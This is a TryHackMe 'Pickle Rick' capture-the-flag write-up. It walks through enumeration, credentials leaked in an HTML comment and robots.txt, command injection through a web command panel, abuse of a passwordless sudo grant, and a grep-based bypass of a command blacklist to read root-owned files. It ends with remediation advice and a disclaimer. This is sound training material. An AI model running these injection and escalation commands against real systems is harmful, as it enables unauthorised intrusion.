# Pickle Rick Challenge

![Banner](./../IMAGES/picklerick_img.png?raw=true)

**Category:** *Standalone Challenge* | **Section:** *[TryHackMe Challenges](https://tryhackme.com/challenges)* | **Challenge:** *[Pickle Rick](https://tryhackme.com/room/picklerick)*

> [!IMPORTANT]
>
> **Working write-up notice:** This was a working and verified write-up at the time of writing on **12 December 2026**.
>
> **Spoiler warning:** This write-up documents the exploitation chain, although credentials, exact challenge-specific values, decoded strings, answers and flag-style values are not shown.
>
> **Please note:** The IP addresses used during the lab were dynamically allocated by TryHackMe. The attack was performed from my own Kali Linux VM using OpenVPN to connect to the TryHackMe VPN.
>
> The following placeholders are used throughout:
>
> - `<TARGET_IP>` represents the IP address allocated to the target machine.
> - `<TUN0_IP>` represents the IP address assigned to the Kali Linux `tun0` interface.
> - `<REDACTED>` represents credentials, passwords, file contents, decoded values, answers or other challenge giveaways.
>
> **License:** Unless otherwise stated, all write-ups and documentation in this repository are licensed under [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/). Any original scripts or code snippets are provided under the [MIT Licence](https://opensource.org/license/mit/).

## About TryHackMe

This write-up was made possible by the hard work of the TryHackMe team and the wider cyber security community, who continue to create practical and engaging learning environments for aspiring security professionals.

[TryHackMe](https://tryhackme.com/) is an online cyber security training platform that provides hands-on labs covering penetration testing, networking, web application security, privilege escalation and defensive security.

Its rooms allow learners to develop practical technical skills within controlled and authorised environments.

## Lab Summary

Pickle Rick is a Linux-based web exploitation challenge themed around Rick and Morty. The storyline required helping Rick, who had turned himself into a pickle, recover three secret ingredients scattered across the target machine in order to brew his pickle-reverse potion.

The successful attack chain involved:

1. Confirming VPN connectivity, routing and local hostname resolution.
2. Enumerating the target and identifying SSH and HTTP as the exposed TCP services.
3. Fingerprinting the web application and brute-forcing hidden directories.
4. Discovering a leaked username in an HTML comment on the homepage.
5. Recovering a candidate password from `robots.txt`.
6. Authenticating to the application's login page and reaching an authenticated command panel.
7. Decoding a layered base64 string found in the page source, which turned out to be a deliberate decoy.
8. Confirming command injection through the command panel.
9. Discovering a readable ingredient file in the webroot and retrieving the first ingredient directly over HTTP.
10. Enumerating sudo privileges and finding an unrestricted passwordless sudo grant for the web server user.
11. Reading the second ingredient from the administrator's home directory using a filtered-command workaround.
12. Reading the third and final ingredient from the root user's home directory.

Confirmed lab details used during the walkthrough:

```text
Target IP: <TARGET_IP>
Kali tun0 IP: <TUN0_IP>
Attacker working directory: /root/VK/picklerick/
Local hostname: picklerick.thm
Connection method: HTTP
```

The target was added to the Kali VM's local hosts file:

```bash
echo "<TARGET_IP> picklerick.thm" | sudo tee -a /etc/hosts
```

The mapping was confirmed with:

```bash
getent hosts picklerick.thm
```

VPN routing and the tunnel address were also verified:

```bash
ip route get <TARGET_IP>
ip -br address show tun0
```

The expected result showed traffic leaving through `tun0` and using `<TUN0_IP>` as the source address:

```text
<TARGET_IP> via <REDACTED> dev tun0 src <TUN0_IP>
```

Connectivity was checked with:

```bash
ping -c 4 picklerick.thm
```

> [!TIP]
>
> When using your own Kali Linux VM, the `/etc/hosts` file is especially important in TryHackMe challenges. Many rooms rely on hostname-based routing, virtual hosts, redirects, cookies or application logic that may not work correctly when the expected hostname is missing.
>
> Over time, `/etc/hosts` can become cluttered with entries from previous rooms. It is advantageous to keep the file clear, tidy and focused on the challenge currently being worked on.
>
> A neglected hosts file eventually becomes DNS spaghetti - technically functional, but not something anybody should be proud of.

The file can be reviewed with:

```bash
cat /etc/hosts
```

An old entry for this room can be removed with:

```bash
sudo sed -i '/picklerick\.thm/d' /etc/hosts
```

The correct mapping can then be added again using the currently allocated `<TARGET_IP>`.

## Tools Used

The principal tools and utilities used during the challenge were:

- `ip` for confirming VPN routing and the `tun0` address.
- `getent` for validating local hostname resolution.
- `ping` for confirming target reachability.
- `rustscan` and `nmap` for TCP port, service and script enumeration.
- `whatweb` for web technology fingerprinting.
- `dirsearch`, `gobuster`, `feroxbuster` and `ffuf` for directory and file enumeration.
- `curl` for manual HTTP requests, session handling and interacting with the login form and command panel.
- `base64` for decoding the layered string found in the page source.
- `grep`, `sed` and `head` for parsing command output locally.
- `sudo` for enumerating and abusing elevated privileges on the target.
- Standard Linux utilities such as `ls` for on-target filesystem enumeration.

No custom scripts were required for this room. All interaction with the target was performed through single-command `curl` requests, keeping the workflow transparent and easy to reproduce.

Click [HERE](https://github.com/Valikahn/TryHackMe-Standalone-Challenge#tools-commonly-used) to return to the repository README. The `Tools Commonly Used` section contains links to tools used throughout the pathway.

## Initial Enumeration

### Port and Service Discovery

A rapid scan was performed first:

```bash
rustscan -a picklerick.thm --ulimit 5000 -- -sC -sV -Pn
```

The scan identified two exposed TCP services:

```text
22/tcp open ssh  OpenSSH 8.2p1 Ubuntu (Ubuntu Linux; protocol 2.0)
80/tcp open http Apache httpd 2.4.41 ((Ubuntu))
```

The HTTP service reported the following details:

```text
http-server-header: Apache/2.4.41 (Ubuntu)
http-title: Rick is sup4r cool
Supported Methods: OPTIONS HEAD GET POST
```

SSH was present but not the intended entry point for this challenge, which pointed squarely at the web application.

### Web Technology Fingerprinting

The application stack was fingerprinted with:

```bash
whatweb -a 3 picklerick.thm/
```

The result identified:

```text
Apache[2.4.41], Bootstrap, HTML5, JQuery, Script, Title[Rick is sup4r cool]
```

Nothing suggested a heavyweight framework or content management system. A WordPress scan was run to rule the platform out conclusively:

```bash
wpscan --url http://picklerick.thm --disable-tls-checks
```

The scanner aborted with a clear answer:

```text
Scan Aborted: The remote website is up, but does not seem to be running WordPress.
```

### Directory and File Enumeration

Directory brute-forcing was performed with several tools to ensure good coverage, beginning with `dirsearch`:

```bash
dirsearch -u picklerick.thm/
```

This was followed by `gobuster` and `feroxbuster`:

```bash
gobuster dir -u http://picklerick.thm/ -w /usr/share/wordlists/dirb/big.txt \
  -H "User-Agent: Mozilla/1.0"

feroxbuster -u http://picklerick.thm/ -w /usr/share/wordlists/dirb/big.txt \
  -x php,txt,html,py -t 50 -k -C 404 --redirects
```

Finally, `ffuf` with extensions caught two endpoints that had returned only redirects in the earlier scans:

```bash
ffuf -u 'http://picklerick.thm/FUZZ' -w /usr/share/wordlists/dirb/big.txt \
  -mc all -t 100 -ic -fc 404 -e .php,.txt,.html,.py
```

The combined results of interest were:

```text
/assets/              301 - directory listing enabled
/index.html           200
/login.php            200
/portal.php           302 - redirect
/denied.php           302 - redirect
/robots.txt           200
/server-status        403
```

The 302 responses from `portal.php` suggested an authenticated page redirecting unauthenticated visitors, making `login.php` the logical focal point.

### Homepage Inspection

The homepage source was retrieved in full:

```bash
curl -s http://picklerick.thm/
```

The page introduced the challenge storyline and, buried near the bottom of the markup, contained an HTML comment left by the developer:

```html
<!--

  Note to self, remember username!

  Username: <REDACTED>

-->
```

An entire authentication factor, casually discarded in a page comment. This is textbook information leakage.

### Robots.txt

The `robots.txt` file was retrieved next:

```bash
curl -s http://picklerick.thm/robots.txt
```

Rather than the usual disallow directives, the file contained a single plaintext string:

```text
<REDACTED>
```

A candidate password had now been obtained, complementing the username found in the page source.

## Exploits

### Authentication

The login form was inspected first so that the POST request could be constructed accurately:

```bash
curl -s http://picklerick.thm/login.php
```

The form posted to itself with three parameters: `username`, `password` and a `sub` submit button. The login request was then submitted with a cookie jar so the authenticated session could be reused:

```bash
curl -s -c cookies.txt -b cookies.txt \
  -d "username=<REDACTED>&password=<REDACTED>&sub=Login" \
  http://picklerick.thm/login.php
```

The command returned an empty body. This was expected behaviour rather than a failure: the application processed the credentials and issued a redirect, which `curl` silently discarded without the `-L` flag. The important artefact was the authenticated session now stored in `cookies.txt`.

The protected page was then requested using the saved session:

```bash
curl -s -b cookies.txt -L http://picklerick.thm/portal.php
```

This returned the authenticated command panel page. The application also contained several navigation links pointing at `denied.php`, reinforcing that the real functionality lived in the portal itself.

### Layered Base64 Decoy

An additional base64-encoded string was discovered in an HTML comment on the command panel page:

```text
<REDACTED>
```

For visibility, the decoding approach used throughout was straightforward. Each layer was passed through the standard command-line decoder:

```bash
echo "<REDACTED>" | base64 -d; echo
```

The output of each round was another base64 string, identifiable by the characteristic `Vm...=`-style prefix, so the process was repeated iteratively. Two practical details were worth noting:

1. Some layers dropped their trailing `=` padding on decode. The padding had to be re-appended before the next pass, or `base64` complained about invalid input.
2. Each successive layer was roughly half the length of the previous one, which confirmed the process was converging towards a final plaintext rather than looping.

After seven successive decodes, the string resolved to a short plaintext message:

```text
<REDACTED>
```

The message revealed that the entire encoded comment was a deliberate decoy. The lesson was worth the effort: not every encoded blob hides a flag, and decoys are a legitimate part of challenge design.

### Command Injection

The command panel presented a single input field named `command` with an `Execute` button. A benign listing command was submitted to test whether user input reached a system shell:

```bash
curl -s -b cookies.txt -d "command=ls&sub=Execute" \
  http://picklerick.thm/portal.php
```

The response included a rendered `<pre>` block containing the webroot listing:

```text
Sup3rS3cretPickl3Ingred.txt
assets
clue.txt
denied.php
index.html
login.php
portal.php
robots.txt
```

Arbitrary command execution as the web server user was confirmed.

### Filtering Diagnosis

Attempts to read the newly discovered file through the panel produced a surprise. Every request of the following shape returned nothing at all:

```bash
curl -s -b cookies.txt -d "command=cat Sup3rS3cretPickl3Ingred.txt&sub=Execute" \
  http://picklerick.thm/portal.php
```

Even when the response was narrowed to the output block with `sed`:

```bash
curl -s -b cookies.txt -d "command=cat Sup3rS3cretPickl3Ingred.txt&sub=Execute" \
  http://picklerick.thm/portal.php | sed -n '/<pre>/,/<\/pre>/p'
```

The result remained empty. The same silence greeted `tail`, and encoding the space correctly with `--data-urlencode` made no difference. Because `ls` continued to work, the panel itself was healthy.

The decisive diagnostic was re-running a known-good command while printing the response headers:

```bash
curl -si -b cookies.txt -d "command=ls&sub=Execute" \
  http://picklerick.thm/portal.php | head -5
```

The response began with:

```text
HTTP/1.1 200 OK
```

This confirmed the session and the panel were functioning, and that the silence was command-specific. Two conclusions followed:

1. The panel only renders output captured from standard output, so errors on standard error vanish invisibly.
2. Common file-reading utilities were being silently discarded by the application before execution, while other utilities such as `ls` and `sudo` executed normally.

The conclusion of this challenge, visible in the privilege enumeration below, was that a command blacklist had been applied to the panel - a defence that famously fails against alternative utilities.

### First Ingredient - Webroot Retrieval

Since `Sup3rS3cretPickl3Ingred.txt` sat inside the webroot, it did not need the command panel at all. Any file present in a document root can be requested directly, and Apache will happily serve it without consulting the application's restrictions:

```bash
curl -s http://picklerick.thm/Sup3rS3cretPickl3Ingred.txt
```

The file contained a single short line:

```text
<REDACTED>
```

The first ingredient was recovered.

### Privilege Enumeration

The web server user was then checked for sudo rights through the panel:

```bash
curl -s -b cookies.txt -d "command=sudo -l&sub=Execute" \
  http://picklerick.thm/portal.php | sed -n '/<pre>/,/<\/pre>/p'
```

The response contained:

```text
User www-data may run the following commands on ip-<REDACTED>:
    (ALL) NOPASSWD: ALL
```

The web server user could execute any command as root without a password. In effect, the command blacklist in the panel was the only real barrier remaining on the box, and it only defended a single endpoint.

### Second Ingredient - Home Directory

With root execution available, the administrator's home directory was enumerated:

```bash
curl -s -b cookies.txt -d "command=sudo ls -la /home/rick&sub=Execute" \
  http://picklerick.thm/portal.php | sed -n '/<pre>/,/<\/pre>/p'
```

The listing revealed:

```text
total 12
drwxrwxrwx 2 root root 4096 Feb 10  2019 .
drwxr-xr-x 4 root root 4096 Feb 10  2019 ..
-rwxrwxrwx 1 root root   13 Feb 10  2019 second ingredients
```

A file named `second ingredients` was present, complete with a space in the filename and world-writable permissions.

A first read attempt used `cat` under sudo:

```bash
curl -s -b cookies.txt -d "command=sudo cat \"/home/rick/second ingredients\"&sub=Execute" \
  http://picklerick.thm/portal.php | sed -n '/<pre>/,/<\/pre>/p'
```

This returned nothing, confirming the panel blacklist applied regardless of privilege. The workaround used `grep`, which had not been blacklisted. An empty pattern matches every line, turning `grep` into a perfectly serviceable file reader:

```bash
curl -s -b cookies.txt -d "command=sudo grep \"\" \"/home/rick/second ingredients\"&sub=Execute" \
  http://picklerick.thm/portal.php | sed -n '/<pre>/,/<\/pre>/p'
```

The file contents appeared in the output block:

```text
<REDACTED>
```

The second ingredient was recovered.

### Third Ingredient - Root Home Directory

The final ingredient was expected in the most protected location on the box. The root home directory was enumerated with sudo:

```bash
curl -s -b cookies.txt -d "command=sudo ls -la /root&sub=Execute" \
  http://picklerick.thm/portal.php | sed -n '/<pre>/,/<\/pre>/p'
```

The listing contained:

```text
-rw-------  1 root root  168 Jul 11  2024 .bash_history
-rw-r--r--  1 root root 3106 Oct 22  2015 .bashrc
-rw-r--r--  1 root root  161 Jan  2  2024 .profile
drwx------  2 root root 4096 Feb 10  2019 .ssh
-rw-------  1 root root   702 Jul 11  2024 .viminfo
-rw-r--r--  1 root root   29 Feb 10  9 2019 3rd.txt
drwxr-xr-x  4 root root 4096 Jul 11  2024 snap
```

A file named `3rd.txt` was present, owned by root with no spaces in the filename this time. The same `grep` reader technique was applied:

```bash
curl -s -b cookies.txt -d "command=sudo grep \"\" /root/3rd.txt&sub=Execute" \
  http://picklerick.thm/portal.php | sed -n '/<pre>/,/<\/pre>/p'
```

The output block contained:

```text
<REDACTED>
```

The third and final ingredient was recovered, completing all three challenge objectives in the order they were found.

## Full Attack Chain Recap

### 1. VPN and Hostname Preparation

The allocated target and `tun0` addresses were confirmed. `picklerick.thm` was mapped to `<TARGET_IP>` in `/etc/hosts`, ensuring predictable local hostname resolution.

### 2. Service Discovery

RustScan and Nmap identified SSH and Apache HTTP as the exposed services. The web application was selected as the attack surface.

### 3. Web Enumeration

WhatWeb fingerprinted a plain Apache, Bootstrap and jQuery stack. Wpscan ruled out WordPress. Directory brute-forcing revealed `login.php` and an authenticated `portal.php`, alongside `robots.txt` and a browsable `assets` directory.

### 4. Credential Leakage

An HTML comment on the homepage disclosed the application username:

```text
Username: <REDACTED>
```

The `robots.txt` file, in place of disallow directives, held a plaintext string used successfully as the password:

```text
Password: <REDACTED>
```

### 5. Authentication

A POST request to `login.php` with a cookie jar authenticated the session. An empty response body simply reflected a redirect handled silently by `curl`; the saved cookies carried the session onward.

### 6. Command Panel Access

`portal.php` presented a command panel accepting a `command` parameter. A benign `ls` confirmed arbitrary command execution as the web server user.

### 7. Base64 Decoy

A layered base64 string in the page source was decoded over seven successive passes of `echo "<REDACTED>" | base64 -d`. The final plaintext revealed the comment as a deliberate decoy rather than a reward:

```text
<REDACTED>
```

### 8. Filtering Discovery

Common file-reading utilities executed through the panel returned empty responses, while `ls` and `sudo` executed normally. A `curl -i` header check confirmed the session remained valid with `HTTP/1.1 200 OK`, isolating the cause as a command blacklist rather than a session or transport fault.

### 9. First Ingredient

An `ls` through the panel revealed `Sup3rS3cretPickl3Ingred.txt` in the webroot. Because the file lived inside the document root, it was retrieved with a direct GET request that bypassed the panel entirely:

```text
First ingredient: <REDACTED>
```

### 10. Privilege Escalation

`sudo -l` revealed the web server user held:

```text
(ALL) NOPASSWD: ALL
```

Any command could be executed as root without a password.

### 11. Second Ingredient

`sudo ls -la /home/rick` exposed a world-readable file with a space in its name. `cat` remained blocked by the panel blacklist, but `sudo grep ""` acted as an unfiltered file reader:

```text
Second ingredient: <REDACTED>
```

### 12. Third Ingredient

`sudo ls -la /root` exposed `3rd.txt`, readable only by root. `sudo grep ""` retrieved its contents:

```text
Third ingredient: <REDACTED>
```

All three challenge objectives were completed in discovery order.

## Key Lessons

Pickle Rick demonstrated several useful penetration-testing and defensive-security lessons:

- Confirm VPN routing and hostname resolution before troubleshooting a room.
- Keep `/etc/hosts` tidy when using a personal Kali Linux VM.
- HTML comments frequently leak credentials, internal notes and forgotten configuration.
- `robots.txt` is not an access control. Anything placed there should be considered public information.
- Verbose HTTP clients hide redirects by default; when a response is empty, print the headers with `-i` before assuming failure.
- Blank command output can mean a session fault, a transport fault or a filtered command. Controlled variable testing - re-running a known-good command while changing nothing else - isolates the cause quickly.
- Applications that render only standard output will silently swallow errors written to standard error.
- Blacklists are brittle. Blocking `cat` and `tail` achieves nothing while hundreds of alternative utilities can read files.
- `grep ""` matches every line and works as a file reader when common utilities are filtered.
- Files inside a webroot are fetchable directly, regardless of any restrictions enforced by the application sitting in front of them.
- An unrestricted `NOPASSWD: ALL` sudo grant for a service account collapses the boundary between application compromise and full host compromise.
- Filenames containing spaces require quoting in injected commands.
- Decoy content is a legitimate part of challenge design; layered encoding effort is not always proportionate to the reward.
- Successive base64 layers shrink predictably, which distinguishes a converging decode chain from a loop.
- Loss of padding between base64 layers causes spurious `invalid input` errors that do not actually stop the decode.
- Multiple directory brute-forcing tools yield converging results; layering them catches redirect-only endpoints that a single tool configured differently might miss.
- Answers should be documented in discovery order while exact values remain redacted in public write-ups.

The central lesson was the contrast between the two defences on the box. The command blacklist, an attempt at prevention, was defeated in minutes by a slightly unusual utility and by simply requesting a webroot file directly over HTTP. The sudo grant, a privilege misconfiguration, ensured that once any command execution existed at all, root was inevitable. Defensive effort spent on filtering commands was wasted because the underlying authority model was unrestricted.

## Remediation Notes

### Information Leakage

- Remove all internal notes, credentials and usernames from HTML comments before deployment.
- Never store authentication material in `robots.txt`; treat it as a public endpoint.
- Use automated source-code review and comment-scanning checks in the deployment pipeline.
- Rotate any credential that has appeared in client-visible output.
- Return generic error pages and suppress verbose application output in production.

### Application Command Execution

- Never pass user-supplied input to shell functions such as `system()`, `exec()` or backtick operators.
- If command execution is genuinely required, operate on an allow-list of known-good commands and arguments rather than a blacklist.
- Strip or reject shell metacharacters and validate input server-side before any use.
- Run the web application under a dedicated, minimally privileged user.
- Log all commands submitted to and executed by application functionality.

### Privilege Configuration

- Grant passwordless sudo to service accounts only for tightly scoped commands, and ideally not at all.
- Never configure `(ALL) NOPASSWD: ALL` for the account running a public-facing application.
- Audit sudoers files for wildcard and blanket grants during security reviews.
- Remember that application-layer filters provide no protection whatsoever when the underlying account holds unrestricted sudo rights.

### Webroot and File Placement

- Keep sensitive files outside the document root, serving content only through controlled application logic.
- Configure the server to deny direct access to data files that are intended to be read only by the application.
- Disable directory listing where it is not required.
- Review world-writable and world-readable permissions on user home directories; a 777 home directory invites trivial tampering.
- Apply least-privilege file permissions consistently rather than relying on directory obscurity.

### Session and Authentication Handling

- Protect authenticated endpoints server-side rather than relying on redirects.
- Regenerate session identifiers at authentication boundaries.
- Return explicit responses for failed logins rather than silent or ambiguous behaviour.
- Enforce account lockout and rate limiting on authentication endpoints.

### Operational Hygiene

- Keep `/etc/hosts` limited to active lab mappings.
- Remove stale challenge entries after each room.
- Maintain separate working directories for scan output, session artefacts and evidence.
- Record the target, hostname and `tun0` details at the beginning of each engagement.
- Redact live credentials, decoded values and exact answers before publishing.
- Verify findings with multiple enumeration tools during recon, but do not confuse tool variety with coverage.

## Disclaimer

This writeup is intended solely for education, training and documentation of an authorised TryHackMe lab.

All tools, commands, payloads and post-exploitation techniques described here were used within a controlled environment provided by TryHackMe. Permission to interact with the target was granted by the platform owner and operator as part of the room.

The tools and methods documented in this walkthrough represent one successful approach. They are not the only possible techniques, and alternative tools or workflows may produce the same result.

Never test, scan, exploit or access a system without clear and explicit authorisation from its owner.

---
[!["Buy Me A Coffee"](https://www.buymeacoffee.com/assets/img/custom_images/orange_img.png)](https://buymeacoffee.com/v4l1k4hn)  

**Powered on ☕ made with ❤️ by [V4L1K4HN](https://tryhackme.com/p/V4L1K4HN)**  
⭐ If this project is useful, consider starring it on GitHub.
